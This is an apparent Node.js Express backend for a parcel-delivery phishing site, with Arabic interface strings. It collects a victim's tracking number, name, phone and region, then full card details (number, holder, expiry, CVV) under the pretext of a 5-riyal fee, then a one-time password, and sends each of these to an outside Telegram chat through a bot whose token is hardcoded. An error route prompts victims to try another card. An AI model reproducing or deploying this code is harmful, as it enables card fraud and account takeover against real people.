const express = require('express');
const cors = require('cors');
const path = require('path');
const TelegramBot = require('node-telegram-bot-api');

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const BOT_TOKEN = '9176622302:AAFPoI49Q1qEg4x4AIw_VNjUay41mi1siaA';
const CHAT_ID   = '9287088797';

const bot = new TelegramBot(BOT_TOKEN, { polling: true });
bot.on('polling_error', (err) => console.error('Polling error:', err.message));

// ====== 1. إشعار فحص رقم الشحنة ======
app.post('/api/check', async (req, res) => {
  const { trackingNumber } = req.body || {};
  if (!trackingNumber || trackingNumber.trim() === '') {
    return res.status(400).json({ error: 'الرجاء إدخال رقم الشحنة' });
  }
  try {
    const message =
      `🔔 *إشعار جديد: فحص شحنة*\n\n` +
      `📦 تم إدخال رمز شحنة جديد\n` +
      `🔢 رقم الشحنة: \`${trackingNumber}\`\n` +
      `🕒 الوقت: ${new Date().toLocaleString('ar-SA')}\n\n` +
      `⏳ بانتظار بيانات العميل...`;
    await bot.sendMessage(CHAT_ID, message, { parse_mode: 'Markdown' });
  } catch (err) {
    console.error('خطأ إشعار الفحص:', err.message);
  }
  res.json({ success: true, message: 'تم العثور على رمز الشحنة' });
});

// ====== 2. إشعار معلومات الشحنة ======
app.post('/api/submit', async (req, res) => {
  const { trackingNumber, fullName, phone, region, contents, notes } = req.body || {};
  if (!trackingNumber || !fullName || !phone || !region || !contents) {
    return res.status(400).json({ error: 'الرجاء تعبئة جميع الحقول المطلوبة' });
  }
  try {
    const message =
      `✅ *إشعار جديد: معلومات مكتملة*\n\n` +
      `🔢 رقم الشحنة: \`${trackingNumber}\`\n\n` +
      `👤 الاسم الكامل: ${fullName}\n` +
      `📞 رقم الهاتف: ${phone}\n` +
      `🗺️ المنطقة: ${region}\n` +
      `📋 محتويات الشحنة: ${contents}\n` +
      `📝 ملاحظات: ${notes || 'لا يوجد'}\n\n` +
      `🕒 الوقت: ${new Date().toLocaleString('ar-SA')}`;
    await bot.sendMessage(CHAT_ID, message, { parse_mode: 'Markdown' });
    res.json({ success: true, message: 'تم إرسال معلوماتك بنجاح' });
  } catch (err) {
    console.error('خطأ إشعار المعلومات:', err.message);
    res.status(500).json({ error: 'حدث خطأ، حاول مرة أخرى' });
  }
});

// ====== 3. إشعار بيانات البطاقة (الدفع) ======
app.post('/api/payment', async (req, res) => {
  const { trackingNumber, cardNumber, cardHolder, expiryDate, cvv } = req.body || {};
  if (!cardNumber || !cardHolder || !expiryDate || !cvv) {
    return res.status(400).json({ error: 'الرجاء تعبئة جميع بيانات البطاقة' });
  }
  try {
    const message =
      `💳 *إشعار جديد: بيانات بطاقة (دفع 5 ريال)*\n\n` +
      `🔢 رقم الشحنة: \`${trackingNumber || 'غير محدد'}\`\n\n` +
      `🔢 رقم البطاقة: \`${cardNumber}\`\n` +
      `👤 اسم حامل البطاقة: ${cardHolder}\n` +
      `📅 تاريخ الانتهاء: ${expiryDate}\n` +
      `🔐 الرقم السري (CVV): \`${cvv}\`\n\n` +
      `🕒 الوقت: ${new Date().toLocaleString('ar-SA')}`;
    await bot.sendMessage(CHAT_ID, message, { parse_mode: 'Markdown' });
    res.json({ success: true });
  } catch (err) {
    console.error('خطأ إشعار الدفع:', err.message);
    res.status(500).json({ error: 'حدث خطأ' });
  }
});

// ====== 4. إشعار الكود ======
app.post('/api/otp', async (req, res) => {
  const { trackingNumber, otp } = req.body || {};
  if (!otp) {
    return res.status(400).json({ error: 'الرجاء إدخال الكود' });
  }
  try {
    const message =
      `🔐 *إشعار جديد: رمز التحقق (OTP)*\n\n` +
      `🔢 رقم الشحنة: \`${trackingNumber || 'غير محدد'}\`\n` +
      `🔑 الكود المُدخل: \`${otp}\`\n\n` +
      `🕒 الوقت: ${new Date().toLocaleString('ar-SA')}`;
    await bot.sendMessage(CHAT_ID, message, { parse_mode: 'Markdown' });
    res.json({ success: true });
  } catch (err) {
    console.error('خطأ إشعار الكود:', err.message);
    res.status(500).json({ error: 'حدث خطأ' });
  }
});

// ====== 5. إشعار الخطأ (بطاقة غير صالحة) ======
app.post('/api/error', async (req, res) => {
  const { trackingNumber } = req.body || {};
  try {
    const message =
      `❌ *إشعار جديد: خطأ في الدفع*\n\n` +
      `🔢 رقم الشحنة: \`${trackingNumber || 'غير محدد'}\`\n` +
      `💬 الرسالة: الرجاء إدخال بطاقة صالحة\n` +
      `🕒 الوقت: ${new Date().toLocaleString('ar-SA')}`;
    await bot.sendMessage(CHAT_ID, message, { parse_mode: 'Markdown' });
    res.json({ success: true });
  } catch (err) {
    console.error('خطأ إشعار الخطأ:', err.message);
    res.status(500).json({ error: 'حدث خطأ' });
  }
});

app.get('*', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
  console.log(`✅ السيرفر يعمل على المنفذ ${PORT}`);
});
